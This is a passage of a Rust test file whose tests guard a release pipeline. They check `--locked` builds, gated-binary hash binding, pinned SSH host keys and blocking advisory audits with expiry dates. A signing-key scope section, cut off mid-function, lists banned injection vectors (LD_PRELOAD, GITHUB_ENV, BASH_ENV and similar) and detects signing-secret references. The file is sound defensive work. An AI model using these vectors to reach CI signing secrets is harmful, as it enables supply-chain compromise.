//! SECREM-02 WP 7.3 tripwires — reproducible, locked, hash-bound
//! release pipeline (FUA-NIST-AGENT-01, -02, -03; 2026-06-09
//! follow-up audit, `per-repo/nist-agent/REPORT.md`).
//!
//! The release pipeline's whole assurance story is "the binary you
//! download is the binary the two-machine reproducibility gate
//! verified, built from the committed `Cargo.lock`". That property
//! lives in `.github/workflows/release.yml` + `Dockerfile.builder` +
//! `scripts/release/build_manifest.py` — none of which the compiler
//! sees. These source-pin tripwires read those files from the repo
//! root and fail the workspace suite if the pipeline regresses:
//!
//! - FUA-01: every `cargo build/test/clippy/run` in the release
//!   workflow carries `--locked` (a stale `Cargo.lock` then fails
//!   the build instead of silently re-resolving), the publish job
//!   `needs:` the reproducibility gate, the binary is built exactly
//!   once (in the gated matrix), and the staged artifact is the
//!   downloaded gate artifact, hash-compared against both machines.
//! - FUA-02: GitHub host keys are pinned literally (Meta API
//!   values), `StrictHostKeyChecking yes`; no `ssh-keyscan` TOFU,
//!   no `accept-new`.
//! - FUA-03: the advisory gate is blocking (no `continue-on-error`
//!   anywhere in the release workflow) and the release path performs
//!   no network `cargo install` — the SBOM tool is pre-cached in
//!   `Dockerfile.builder`.
//!
//! Lives in `nist-agent-release` because this crate owns the release
//! manifest format the pipeline produces (same placement rationale
//! as `runbook_coverage.rs`).

use std::fs;
use std::path::PathBuf;

fn repo_root() -> PathBuf {
    // CARGO_MANIFEST_DIR points at the crate; the repo root is two
    // levels up (`crates/<name>/Cargo.toml`).
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf()
}

fn read_repo_file(rel: &str) -> String {
    let path = repo_root().join(rel);
    fs::read_to_string(&path).unwrap_or_else(|e| panic!("cannot read {}: {e}", path.display()))
}

fn release_workflow() -> String {
    read_repo_file(".github/workflows/release.yml")
}

/// True iff `needle` occurs on an *effective* line of `text` — i.e.
/// not on a YAML / embedded-shell comment line. A `continue-on-error:`
/// key or an `ssh-keyscan` invocation only takes effect on a
/// non-comment line; comments are allowed to *mention* the banned
/// constructs (e.g. to document why they are banned).
fn effective_contains(text: &str, needle: &str) -> bool {
    text.lines()
        .map(str::trim_start)
        .filter(|l| !l.starts_with('#'))
        .any(|l| l.contains(needle))
}

/// FUA-NIST-AGENT-01 (locked closure): every cargo invocation in the
/// release workflow that resolves dependencies must pass `--locked`,
/// so the shipped artifact's dependency closure is exactly the
/// committed `Cargo.lock` — and an out-of-date lockfile fails the
/// release instead of being silently re-resolved.
#[test]
fn every_release_cargo_invocation_is_locked() {
    let wf = release_workflow();
    // Subcommands that resolve/build the dependency graph. `cargo
    // fmt` takes no `--locked`; `cargo audit` reads Cargo.lock
    // directly; `cargo install` is banned outright by
    // `release_path_needs_no_network_tool_install`.
    let must_lock = ["cargo build", "cargo test", "cargo clippy", "cargo run"];
    let mut violations = Vec::new();
    for (idx, line) in wf.lines().enumerate() {
        let trimmed = line.trim_start();
        if trimmed.starts_with('#') {
            continue; // YAML / embedded-shell comment
        }
        for needle in must_lock {
            if trimmed.contains(needle) && !trimmed.contains("--locked") {
                violations.push(format!("release.yml:{}: {}", idx + 1, trimmed));
            }
        }
    }
    assert!(
        violations.is_empty(),
        "release workflow cargo invocations missing --locked \
         (FUA-NIST-AGENT-01):\n{}",
        violations.join("\n")
    );
}

/// The release signer runs from its own lockfile (scripts/release) with
/// the signing key, so the blocking release audit must cover that
/// lockfile too, not only the workspace's.
#[test]
fn release_audit_covers_the_signer_lockfile() {
    let wf = release_workflow();
    let lines: Vec<&str> = wf.lines().collect();
    let step_starts: Vec<usize> = (0..lines.len())
        .filter(|&i| lines[i].trim_start().starts_with("- name:"))
        .collect();
    let step_of = |i: usize| step_starts.iter().rev().find(|&&s| s <= i).copied();
    let audit_line = (0..lines.len())
        .find(|&i| {
            let t = lines[i].trim_start();
            !t.starts_with('#')
                && t.starts_with("cargo audit")
                && t.contains("--file scripts/release/Cargo.lock")
        })
        .expect("release.yml must run cargo audit --file scripts/release/Cargo.lock");
    let audit_step = step_of(audit_line).expect("the signer audit sits in a step");
    assert!(
        lines[audit_step].contains("cargo-audit gate"),
        "the signer audit must be part of the blocking cargo-audit gate step"
    );
    let step_end = step_starts
        .iter()
        .find(|&&s| s > audit_step)
        .copied()
        .unwrap_or(lines.len());
    assert!(
        !lines[audit_step..step_end]
            .iter()
            .any(|l| l.contains("continue-on-error") || l.contains("|| true")),
        "the cargo-audit gate step must not tolerate a failing audit"
    );
    let sign_step = step_starts
        .iter()
        .copied()
        .find(|&s| lines[s].contains("sign release manifest"))
        .expect("release.yml has a sign release manifest step");
    assert!(
        audit_step < sign_step,
        "the signer audit must run before signing"
    );
}

/// FUA-NIST-AGENT-01 (hash binding): the artifact that ships must BE
/// the artifact the reproducibility gate verified — same job
/// artifact, hash-compared, never a third rebuild between the check
/// and the publish.
#[test]
fn shipped_binary_is_the_repro_gated_artifact() {
    let wf = release_workflow();

    // The publish job must depend on the reproducibility gate.
    assert!(
        wf.contains("needs: repro-compare"),
        "release.yml: the build/sign/publish job no longer `needs: \
         repro-compare` — publish is decoupled from the \
         reproducibility gate (FUA-NIST-AGENT-01)"
    );

    // The release binary is built exactly once — inside the gated
    // repro matrix. A second `cargo build --release --bin
    // citrate-agent` means an uncompared third binary ships.
    let builds = wf
        .matches("cargo build --release --bin citrate-agent")
        .count();
    assert_eq!(
        builds, 1,
        "release.yml: expected exactly one `cargo build --release \
         --bin citrate-agent` (the gated matrix build); found \
         {builds}. A rebuild outside the matrix ships an uncompared \
         binary (FUA-NIST-AGENT-01)"
    );

    // The gate's machine-A binary is carried forward as a workflow
    // artifact (uploaded by the matrix, downloaded by the publish
    // job)...
    assert!(
        wf.matches("bin-machine-A").count() >= 2,
        "release.yml: the gated binary artifact `bin-machine-A` is \
         not both uploaded by the repro matrix and downloaded by the \
         publish job (FUA-NIST-AGENT-01)"
    );

    // ...the publish job re-hashes it against BOTH machine hashes
    // before staging...
    assert!(
        wf.contains(r#"[ "$sha_bin" != "$sha_a" ]"#),
        "release.yml: publish job no longer hash-compares the \
         downloaded gated binary against the machine-A/B \
         reproducibility hashes (FUA-NIST-AGENT-01)"
    );

    // ...and the staged binary is that downloaded artifact, not a
    // local target/ build product.
    assert!(
        wf.contains("gated-bin/citrate-agent release-staging/bin/"),
        "release.yml: the staged release binary is not the \
         downloaded reproducibility-gated artifact \
         (FUA-NIST-AGENT-01)"
    );
}

/// FUA-NIST-AGENT-01 (manifest binding): the release manifest builder
/// is told the gate hash and refuses to write a manifest whose staged
/// binary hashes differently.
#[test]
fn manifest_step_binds_the_gated_hash() {
    let wf = release_workflow();
    assert!(
        wf.contains("--expect \"bin/citrate-agent=${{ steps.gate.outputs.gated_sha256 }}\""),
        "release.yml: build_manifest.py is no longer passed \
         `--expect bin/citrate-agent=<gated sha>` — the signed \
         manifest is not bound to the reproducibility-gate hash \
         (FUA-NIST-AGENT-01)"
    );
}

/// FUA-NIST-AGENT-02: the deploy-key SSH trust root is pinned, not
/// TOFU. GitHub's published host keys (Meta API,
/// <https://api.github.com/meta>) are written literally and host-key
/// checking is strict; `ssh-keyscan` and `accept-new` trust whatever
/// answers on the wire during the run.
#[test]
fn github_host_keys_are_pinned_not_tofu() {
    let wf = release_workflow();
    assert!(
        !effective_contains(&wf, "ssh-keyscan"),
        "release.yml: ssh-keyscan reintroduced — host key taken on \
         trust from the network at run time (FUA-NIST-AGENT-02)"
    );
    assert!(
        !effective_contains(&wf, "accept-new"),
        "release.yml: StrictHostKeyChecking accept-new reintroduced \
         — first connection trusts an unverified key \
         (FUA-NIST-AGENT-02)"
    );
    assert!(
        wf.contains("StrictHostKeyChecking yes"),
        "release.yml: StrictHostKeyChecking is not `yes` \
         (FUA-NIST-AGENT-02)"
    );
    // GitHub's published Ed25519 host key — the literal pin.
    assert!(
        wf.contains("AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl"),
        "release.yml: pinned GitHub Ed25519 host key missing from \
         known_hosts (FUA-NIST-AGENT-02)"
    );
}

/// FUA-NIST-AGENT-03 (blocking advisories): no step in the release
/// workflow may be `continue-on-error` — in particular the
/// `cargo audit` gate. Advisories block a tagged release; accepting
/// one requires an explicit ignore in the audit configuration, not a
/// soft-fail step.
#[test]
fn advisory_gate_blocks_release() {
    let wf = release_workflow();
    assert!(
        !effective_contains(&wf, "continue-on-error"),
        "release.yml: a continue-on-error step reappeared — the \
         release can ship past a failing gate (FUA-NIST-AGENT-03)"
    );
}

/// FUA-NIST-AGENT-03 (no network installs): the release path performs
/// no `cargo install` — every tool it needs (cargo-audit, cargo-deny,
/// cargo-cyclonedx) is pre-cached in the hermetic builder image.
#[test]
fn release_path_needs_no_network_tool_install() {
    let wf = release_workflow();
    assert!(
        !effective_contains(&wf, "cargo install"),
        "release.yml: a release-time `cargo install` reappeared — \
         network tool fetch inside the signing pipeline \
         (FUA-NIST-AGENT-03)"
    );
    let dockerfile = read_repo_file("Dockerfile.builder");
    assert!(
        dockerfile.contains("cargo install cargo-cyclonedx --locked"),
        "Dockerfile.builder: cargo-cyclonedx is no longer pre-cached \
         in the builder image — the SBOM step would need a network \
         install at release time (FUA-NIST-AGENT-03)"
    );
}

// ---------------------------------------------------------------
// Behavioral pin: scripts/release/build_manifest.py `--expect`
// hash binding (FUA-NIST-AGENT-01 manifest half).
// ---------------------------------------------------------------

mod build_manifest_expect {
    use super::repo_root;
    use std::fs;
    use std::path::{Path, PathBuf};
    use std::process::Command;

    /// Fresh scratch dir under target/ (kept out of the source tree;
    /// unique per test so parallel runs don't collide).
    fn scratch(tag: &str) -> PathBuf {
        let dir = repo_root()
            .join("target")
            .join("tmp-release-tripwires")
            .join(format!("{tag}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(dir.join("staging/bin")).unwrap();
        dir
    }

    fn run_build_manifest(dir: &Path, expect: Option<&str>) -> (bool, String) {
        let script = repo_root().join("scripts/release/build_manifest.py");
        let mut cmd = Command::new("python3");
        cmd.arg(script)
            .args(["--version", "v0.0.0-test"])
            .args(["--git-rev", "deadbeef"])
            .arg("--staging")
            .arg(dir.join("staging"))
            .arg("--out")
            .arg(dir.join("release.manifest.toml"));
        if let Some(e) = expect {
            cmd.args(["--expect", e]);
        }
        let out = cmd
            .output()
            .expect("python3 must be runnable (CI + dev hosts ship it)");
        let combined = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        (out.status.success(), combined)
    }

    fn sha256_hex(bytes: &[u8]) -> String {
        use sha2::{Digest, Sha256};
        hex::encode(Sha256::digest(bytes))
    }

    #[test]
    fn expect_with_matching_hash_succeeds_and_manifest_carries_it() {
        let dir = scratch("match");
        let body = b"gated binary bytes";
        fs::write(dir.join("staging/bin/citrate-agent"), body).unwrap();
        let sha = sha256_hex(body);

        let (ok, log) = run_build_manifest(&dir, Some(&format!("bin/citrate-agent={sha}")));
        assert!(ok, "matching --expect must succeed; output:\n{log}");

        let manifest = fs::read_to_string(dir.join("release.manifest.toml")).unwrap();
        assert!(
            manifest.contains(&format!("sha256 = \"0x{sha}\"")),
            "manifest must carry the gated hash; got:\n{manifest}"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn expect_with_mismatched_hash_refuses_to_write_a_manifest() {
        let dir = scratch("mismatch");
        fs::write(
            dir.join("staging/bin/citrate-agent"),
            b"tampered after gate",
        )
        .unwrap();
        let wrong = "0".repeat(64);

        let (ok, log) = run_build_manifest(&dir, Some(&format!("bin/citrate-agent={wrong}")));
        assert!(
            !ok,
            "mismatched --expect must fail the manifest build \
             (FUA-NIST-AGENT-01); output:\n{log}"
        );
        assert!(
            !dir.join("release.manifest.toml").exists(),
            "no manifest may be written on a gate-hash mismatch"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn expect_for_a_path_missing_from_staging_fails() {
        let dir = scratch("missing");
        // Staging contains no bin/ at all — the expected artifact
        // never arrived; the manifest must not paper over it.
        let sha = "1".repeat(64);
        let (ok, log) = run_build_manifest(&dir, Some(&format!("bin/citrate-agent={sha}")));
        assert!(
            !ok,
            "--expect for an absent staged path must fail \
             (FUA-NIST-AGENT-01); output:\n{log}"
        );
        let _ = fs::remove_dir_all(&dir);
    }
}

#[test]
fn release_builder_provisions_python_for_the_ci_gate_tests() {
    // `cargo test --workspace --release` runs inside Dockerfile.builder,
    // and tests/ci_gate_tripwires.rs drives the Python CI gates, so the
    // builder must ship python3.
    let dockerfile = read_repo_file("Dockerfile.builder");
    assert!(
        dockerfile
            .lines()
            .filter(|l| !l.trim_start().starts_with('#'))
            .any(|l| l.split_whitespace().any(|w| w == "python3")),
        "Dockerfile.builder must apt-install python3 for the CI gate tests"
    );
}

// ── time-boxed advisory ignores ─────────────────────────────────────

/// Days since 1970-01-01 for a proleptic Gregorian date (H. Hinnant's
/// `days_from_civil`).
fn days_from_civil(y: i64, m: i64, d: i64) -> i64 {
    let y = if m <= 2 { y - 1 } else { y };
    let era = if y >= 0 { y } else { y - 399 } / 400;
    let yoe = y - era * 400;
    let mp = (m + 9) % 12;
    let doy = (153 * mp + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146_097 + doe - 719_468
}

fn days_in_month(y: i64, m: i64) -> i64 {
    match m {
        1 | 3 | 5 | 7 | 8 | 10 | 12 => 31,
        4 | 6 | 9 | 11 => 30,
        2 if (y % 4 == 0 && y % 100 != 0) || y % 400 == 0 => 29,
        2 => 28,
        _ => 0,
    }
}

/// Parse an exact `YYYY-MM-DD` Gregorian date to days since the epoch;
/// None for anything else (wrong shape, month 13, February 30, ...).
fn parse_date(s: &str) -> Option<i64> {
    let b = s.as_bytes();
    if b.len() != 10 || b[4] != b'-' || b[7] != b'-' {
        return None;
    }
    let num = |r: std::ops::Range<usize>| -> Option<i64> {
        let part = s.get(r)?;
        part.bytes()
            .all(|c| c.is_ascii_digit())
            .then(|| part.parse().ok())
            .flatten()
    };
    let (y, m, d) = (num(0..4)?, num(5..7)?, num(8..10)?);
    (1..=days_in_month(y, m))
        .contains(&d)
        .then(|| days_from_civil(y, m, d))
}

/// The expiry day named by an `EXPIRES YYYY-MM-DD` token in `text`, if
/// any. The token must be exactly a valid Gregorian date followed by the
/// end of the text or a non-date character (space, quote, `;`, `,`, `)`).
/// Panics on a malformed token, or on more than one EXPIRES, so a typo
/// cannot silently move, extend or disable a window.
fn expiry_in(text: &str, id: &str) -> Option<i64> {
    let mut found = text.match_indices("EXPIRES ");
    let (at, _) = found.next()?;
    assert!(found.next().is_none(), "{id}: more than one EXPIRES");
    let rest = &text[at + "EXPIRES ".len()..];
    let token: String = rest
        .chars()
        .take_while(|c| c.is_ascii_alphanumeric() || *c == '-')
        .collect();
    Some(parse_date(&token).unwrap_or_else(|| panic!("{id}: malformed EXPIRES date {token:?}")))
}

/// Effective `[advisories] ignore` entries of deny.toml, each with the
/// expiry written in its reason. Entries may be `{ id, reason }` tables
/// or bare id strings (no reason, so no window).
fn deny_ignores(text: &str) -> Vec<(String, Option<i64>)> {
    let doc: toml::Value = toml::from_str(text).expect("deny.toml parses");
    let Some(list) = doc
        .get("advisories")
        .and_then(|a| a.get("ignore"))
        .and_then(|i| i.as_array())
    else {
        return Vec::new();
    };
    list.iter()
        .map(|e| match e {
            toml::Value::String(id) => (id.clone(), None),
            toml::Value::Table(t) => {
                let id = t
                    .get("id")
                    .and_then(|v| v.as_str())
                    .expect("ignore table has an id")
                    .to_string();
                let reason = t.get("reason").and_then(|v| v.as_str()).unwrap_or("");
                let until = expiry_in(reason, &id);
                (id, until)
            }
            other => panic!("unexpected deny.toml ignore entry: {other:?}"),
        })
        .collect()
}

/// The value part of a TOML line: everything before a `#` that starts a
/// comment outside a basic (`"`) or literal (`'`) string.
fn toml_value_part(line: &str) -> &str {
    let mut quote: Option<char> = None;
    let mut escaped = false;
    for (i, c) in line.char_indices() {
        match quote {
            Some('"') if escaped => escaped = false,
            Some('"') if c == '\\' => escaped = true,
            Some(q) if c == q => quote = None,
            Some(_) => {}
            None if c == '"' || c == '\'' => quote = Some(c),
            None if c == '#' => return &line[..i],
            None => {}
        }
    }
    line
}

/// Effective `[advisories] ignore` ids of .cargo/audit.toml (read from the
/// parsed TOML, so any quoting or layout counts), each with the expiry
/// written in the comment of the one line whose value part holds it.
/// Panics when an id that carries an EXPIRES anywhere cannot be tied to
/// exactly one entry line holding only that entry, so a window cannot be
/// dropped by layout.
fn audit_ignores(text: &str) -> Vec<(String, Option<i64>)> {
    let doc: toml::Value = toml::from_str(text).expect(".cargo/audit.toml parses");
    let ids: Vec<String> = doc
        .get("advisories")
        .and_then(|a| a.get("ignore"))
        .and_then(|i| i.as_array())
        .map(|l| {
            l.iter()
                .map(|v| {
                    v.as_str()
                        .expect("audit ignore entries are strings")
                        .to_string()
                })
                .collect()
        })
        .unwrap_or_default();
    // Every EXPIRES written in an entry line's comment must belong to the
    // single entry on that line.
    for line in text.lines().filter(|l| !l.trim_start().starts_with('#')) {
        let value = toml_value_part(line);
        if line[value.len()..].contains("EXPIRES ") {
            assert_eq!(
                value.matches("RUSTSEC-").count(),
                1,
                "an EXPIRES comment must sit on a line holding exactly one entry: {line}"
            );
        }
    }
    // A window on a comment-only line inside the ignore array cannot be
    // tied to an entry, whatever it names.
    let mut in_array = false;
    for line in text.lines() {
        let value = toml_value_part(line).trim();
        if !in_array && value.starts_with("ignore") && value.contains('[') {
            in_array = !value.contains(']');
            continue;
        }
        if in_array {
            if value.is_empty() && line.contains("EXPIRES ") {
                panic!("an EXPIRES on its own comment line inside the ignore array: {line}");
            }
            if value.contains(']') {
                in_array = false;
            }
        }
    }
    // A window written anywhere else for an ignored id (a preceding
    // comment line, another entry's comment) cannot be tied to its entry.
    for line in text.lines() {
        if !line.contains("EXPIRES ") {
            continue;
        }
        let value = toml_value_part(line);
        for id in &ids {
            if line.contains(id.as_str())
                && !(value.contains(&format!("\"{id}\"")) || value.contains(&format!("'{id}'")))
            {
                panic!("{id}: an EXPIRES outside its own entry line cannot be tied to it: {line}");
            }
        }
    }
    ids.iter()
        .map(|id| {
            let quoted = [format!("\"{id}\""), format!("'{id}'")];
            let holds = |l: &str| {
                quoted
                    .iter()
                    .any(|q| toml_value_part(l).contains(q.as_str()))
            };
            let lines: Vec<&str> = text.lines().filter(|l| holds(l)).collect();
            // An id spelled with escapes decodes to the same advisory but
            // cannot be found in the text; require the literal spelling so
            // its window can always be read.
            assert!(
                !lines.is_empty(),
                "{id}: write the ignore entry literally (no escapes) so its EXPIRES can be read"
            );
            let comment_of = |l: &'_ str| -> String { l[toml_value_part(l).len()..].to_string() };
            let mentions_expiry = text
                .lines()
                .any(|l| l.contains("EXPIRES ") && l.contains(id.as_str()));
            assert!(
                lines.len() == 1 || !lines.iter().any(|l| l.contains("EXPIRES ")),
                "{id}: listed on several lines while one carries an EXPIRES; keep one entry"
            );
            let until = match lines.as_slice() {
                [line] => {
                    let value = toml_value_part(line);
                    let entries = value.matches("RUSTSEC-").count();
                    let until = expiry_in(&comment_of(line), id);
                    assert!(
                        until.is_none() || entries == 1,
                        "{id}: an EXPIRES must sit on a line holding only its own entry: {line}"
                    );
                    until
                }
                _ => None,
            };
            assert!(
                until.is_some() || !mentions_expiry || lines.len() == 1,
                "{id}: its EXPIRES cannot be tied to exactly one entry line"
            );
            (id.clone(), until)
        })
        .collect()
}

/// Advisories whose ignore must always be time-boxed while present.
const MUST_BE_TIME_BOXED: &[&str] = &[
    "RUSTSEC-2026-0387",
    "RUSTSEC-2025-0055",
    "RUSTSEC-2026-0620",
];

/// Problems with the two advisory gates' ignore policies as of `today`
/// (days since epoch).
fn advisory_policy_problems(deny: &str, audit: &str, today: i64) -> Vec<String> {
    let deny = deny_ignores(deny);
    let audit = audit_ignores(audit);
    let mut problems = Vec::new();
    for (file, entries) in [("deny.toml", &deny), (".cargo/audit.toml", &audit)] {
        for (id, until) in entries.iter() {
            match until {
                Some(day) if today > *day => {
                    problems.push(format!("{file}: {id} is past its EXPIRES date"))
                }
                None if MUST_BE_TIME_BOXED.contains(&id.as_str()) => problems.push(format!(
                    "{file}: {id} must carry an EXPIRES date while ignored"
                )),
                _ => {}
            }
        }
    }
    // An advisory ignored by both gates keeps one window.
    for (id, until) in &deny {
        if let Some((_, other)) = audit.iter().find(|(a, _)| a == id) {
            if other != until {
                problems.push(format!(
                    "{id}: deny.toml and .cargo/audit.toml windows differ"
                ));
            }
        }
    }
    problems
}

/// cargo-deny and cargo-audit apply ignore entries without a date check,
/// so this enforces the `EXPIRES YYYY-MM-DD` written next to them in
/// deny.toml (CI `cargo deny`) and .cargo/audit.toml (the release
/// `cargo audit` gate): once a date passes, the suite fails until the
/// advisory is fixed or the window is renewed.
#[test]
fn time_boxed_advisory_ignores_have_not_expired() {
    let deny = read_repo_file("deny.toml");
    let audit = read_repo_file(".cargo/audit.toml");
    let today = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .expect("clock after 1970")
        .as_secs() as i64
        / 86_400;
    let problems = advisory_policy_problems(&deny, &audit, today);
    assert!(problems.is_empty(), "advisory ignore policy: {problems:#?}");
}

#[test]
fn advisory_expiry_policy_catches_expiry_typos_and_drift() {
    assert_eq!(days_from_civil(1970, 1, 1), 0);
    assert_eq!(parse_date("2027-01-31"), Some(20_849));
    assert_eq!(parse_date("2028-02-29"), Some(days_from_civil(2028, 2, 29)));
    for bad in [
        "2027-02-29",
        "2027-02-31",
        "2027-01-91",
        "2027-13-01",
        "2027-00-10",
        "27-01-31",
        "2027-1-31x",
        "2027/01/31",
        "2027-01-311",
    ] {
        assert_eq!(parse_date(bad), None, "{bad} must be rejected");
    }
    let deny = r#"[advisories]
ignore = [
    { id = "RUSTSEC-2026-0387", reason = "x; EXPIRES 2027-01-31" },
    { id = "RUSTSEC-0000-0002", reason = "no window" },
]
"#;
    let audit = "[advisories]\nignore = [\n    \"RUSTSEC-2026-0387\", # x; EXPIRES 2027-01-31\n]\n";
    let last_day = 20_849;
    assert!(advisory_policy_problems(deny, audit, last_day).is_empty());
    // The first UTC day after the window fails, in both files.
    assert_eq!(advisory_policy_problems(deny, audit, last_day + 1).len(), 2);
    // Removing the advisory entirely (fixed upstream) is allowed.
    let none = "[advisories]\nignore = []\n";
    assert!(advisory_policy_problems(none, none, last_day + 400).is_empty());
    // Dropping the window while still ignoring is not.
    let unboxed = deny.replace("x; EXPIRES 2027-01-31", "x");
    assert!(!advisory_policy_problems(&unboxed, none, last_day).is_empty());
    // The two gates must agree on the window.
    let later = audit.replace("2027-01-31", "2027-06-30");
    assert!(!advisory_policy_problems(deny, &later, last_day).is_empty());
    // Any TOML spelling of an effective ignore is seen: a literal string,
    // several ids on one line; an id named only in a comment is not.
    let literal = "[advisories]\nignore = ['RUSTSEC-2026-0387']\n";
    assert!(!advisory_policy_problems(none, literal, last_day).is_empty());
    let two = "[advisories]\nignore = [\"RUSTSEC-0000-0009\", \"RUSTSEC-2026-0387\"]\n";
    assert_eq!(audit_ignores(two).len(), 2);
    assert!(!advisory_policy_problems(none, two, last_day).is_empty());
    let comment_only = "[advisories]\nignore = [] # \"RUSTSEC-2026-0387\" was fixed\n";
    assert!(audit_ignores(comment_only).is_empty());
    // An id quoted in another entry's comment must not hide its own window.
    let neighbour = "[advisories]\nignore = [\n    \"RUSTSEC-0000-0011\", # see \"RUSTSEC-0000-0012\"\n    \"RUSTSEC-0000-0012\", # EXPIRES 2027-01-31\n]\n";
    assert_eq!(
        audit_ignores(neighbour),
        vec![
            ("RUSTSEC-0000-0011".to_string(), None),
            ("RUSTSEC-0000-0012".to_string(), Some(last_day)),
        ]
    );
    assert_eq!(
        advisory_policy_problems(none, neighbour, last_day + 1).len(),
        1
    );
    // An EXPIRES on a line with two entries is ambiguous; a trailing
    // character after the date is a typo.
    let ambiguous = "[advisories]\nignore = [\"RUSTSEC-0000-0009\", \"RUSTSEC-2026-0387\"] # EXPIRES 2027-01-31\n";
    assert!(std::panic::catch_unwind(|| audit_ignores(ambiguous)).is_err());
    let trailing = deny.replace("EXPIRES 2027-01-31", "EXPIRES 2027-01-311");
    assert!(std::panic::catch_unwind(|| deny_ignores(&trailing)).is_err());
    let impossible = deny.replace("EXPIRES 2027-01-31", "EXPIRES 2027-02-30");
    assert!(std::panic::catch_unwind(|| deny_ignores(&impossible)).is_err());
    // An escaped spelling of an id (decodes to the same advisory) and an
    // EXPIRES comment on a line with no entry both fail closed.
    let escaped =
        "[advisories]\nignore = [\n    \"RUSTSEC-0000-\\u00300013\", # EXPIRES 2027-01-31\n]\n";
    assert!(std::panic::catch_unwind(|| audit_ignores(escaped)).is_err());
    let orphan = "[advisories]\nignore = [\n    \"RUSTSEC-0000-0014\",\n] # EXPIRES 2027-01-31\n";
    assert!(std::panic::catch_unwind(|| audit_ignores(orphan)).is_err());
    let preceding = "[advisories]\nignore = [\n    # RUSTSEC-0000-0015 EXPIRES 2027-01-31\n    \"RUSTSEC-0000-0015\",\n]\n";
    assert!(std::panic::catch_unwind(|| audit_ignores(preceding)).is_err());
    // A window on its own comment line inside the ignore array, even
    // without the id, cannot be tied to an entry either.
    let detached = "[advisories]\nignore = [\n    # reason; EXPIRES 2027-01-31\n    \"RUSTSEC-0000-0016\",\n]\n";
    assert!(std::panic::catch_unwind(|| audit_ignores(detached)).is_err());
    // A duplicated entry whose copy carries the window cannot hide it.
    let duplicated = "[advisories]\nignore = [\n    \"RUSTSEC-0000-0017\", # EXPIRES 2027-01-31\n    \"RUSTSEC-0000-0017\",\n]\n";
    assert!(std::panic::catch_unwind(|| audit_ignores(duplicated)).is_err());
}

// ── signing-key scope ────────────────────────────────────────────────

/// Signing-key isolation for the release workflow. A secret other than
/// the two read-only deploy keys is treated as signing material, and
/// may only be in scope in a job that compiles and runs no repository
/// or dependency code: no checkout, no compiler or interpreter, no
/// action other than artifact transfer, and only an allowlist of shell
/// commands. Otherwise a dependency build script or proc macro (or a
/// step that tampers with the runner first) could read it.
mod signing_key_scope {
    use std::ops::Range;

    /// Secrets that are not signing material: the read-only deploy keys
    /// the build jobs use to fetch federation deps, and the job token.
    const NON_SIGNING_SECRETS: &[&str] = &[
        "AGENT_RUNTIME_DEPLOY_KEY",
        "CHAIN_DEPLOY_KEY",
        "GITHUB_TOKEN",
    ];

    /// The only actions a job holding signing material may use.
    /// Exact upstream commits: GitHub also resolves a fork's commit
    /// through the parent repository, so a name prefix is not enough.
    const ALLOWED_ACTIONS: &[&str] = &[
        "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093",
        "actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02",
    ];

    /// GitHub-hosted runner labels a signing job may use.
    const HOSTED_RUNNERS: &[&str] = &["ubuntu-latest", "ubuntu-24.04", "ubuntu-22.04"];

    /// The only commands a job holding signing material may run (shell
    /// keywords and builtins, hashing, and the prebuilt signer).
    const ALLOWED_COMMANDS: &[&str] = &[
        "set",
        "echo",
        "exit",
        "test",
        "[",
        "true",
        "false",
        "fi",
        "sha256sum",
        "chmod",
        "./signer-bin/sign-manifest",
    ];

    /// Keywords that introduce a command (the command follows them).
    const LEADING_KEYWORDS: &[&str] = &["if", "then", "else", "elif", "!"];

    /// Strings that, anywhere in such a job, could change what later
    /// steps execute or run code outside the allowlist.
    const BANNED_IN_SIGNING_JOB: &[&str] = &["GITHUB_ENV", "GITHUB_PATH", "LD_PRELOAD", "`", "${!"];

    /// Secrets other workflows may use: the deploy keys, the job token
    /// and the claim grader's API keys. Anything else outside release.yml
    /// is treated as signing material.
    const OTHER_WORKFLOW_SECRETS: &[&str] = &[
        "AGENT_RUNTIME_DEPLOY_KEY",
        "CHAIN_DEPLOY_KEY",
        "GITHUB_TOKEN",
        "ANTHROPIC_API_KEY",
        "OPENAI_API_KEY",
    ];

    /// Env names that change what a shell or an action executes.
    const BANNED_ENV_NAMES: &[&str] = &[
        "BASH_ENV",
        "ENV",
        "PATH",
        "IFS",
        "CDPATH",
        "SHELLOPTS",
        "BASHOPTS",
        "PS4",
        "HOME",
        "TMPDIR",
    ];
    const BANNED_ENV_PREFIXES: &[&str] = &[
        "LD_",
        "DYLD_",
        "NODE_",
        "GITHUB_",
        "RUNNER_",
        "ACTIONS_",
        "BASH_FUNC",
        "PYTHON",
        "PERL",
    ];

    /// Job keys a signing job may not set: each changes where or how its
    /// steps run, or puts env in every step.
    const BANNED_JOB_KEYS: &[&str] = &["defaults:", "container:", "services:", "env:"];

    fn indent(line: &str) -> usize {
        line.len() - line.trim_start().len()
    }

    fn is_effective(line: &str) -> bool {
        let t = line.trim_start();
        !t.is_empty() && !t.starts_with('#')
    }

    /// A YAML line without a trailing ` # comment` (outside quotes).
    fn strip_comment(line: &str) -> &str {
        let mut quote: Option<char> = None;
        let mut prev = ' ';
        for (i, c) in line.char_indices() {
            match quote {
                Some(q) if c == q => quote = None,
                Some(_) => {}
                None if c == '"' || c == '\'' => quote = Some(c),
                None if c == '#' && prev.is_whitespace() => return line[..i].trim_end(),
                None => {}
            }
            prev = c;
        }
        line.trim_end()
    }

    /// True iff `line` names a signing secret, or reaches secrets
    /// dynamically. Expression names are case-insensitive and may carry
    /// whitespace, so matching ignores both.
    pub(super) fn references_signing_secret(line: &str) -> bool {
        references_secret_outside(line, NON_SIGNING_SECRETS)
    }

    /// True iff `line` names a secret not in `allowed`, or reaches secrets
    /// dynamically.
    fn references_secret_outside(line: &str, allowed: &[&str]) -> bool {
        if !is_effective(line) {
            return false;
        }
        let l: String = line
            .to_ascii_lowercase()
            .chars()
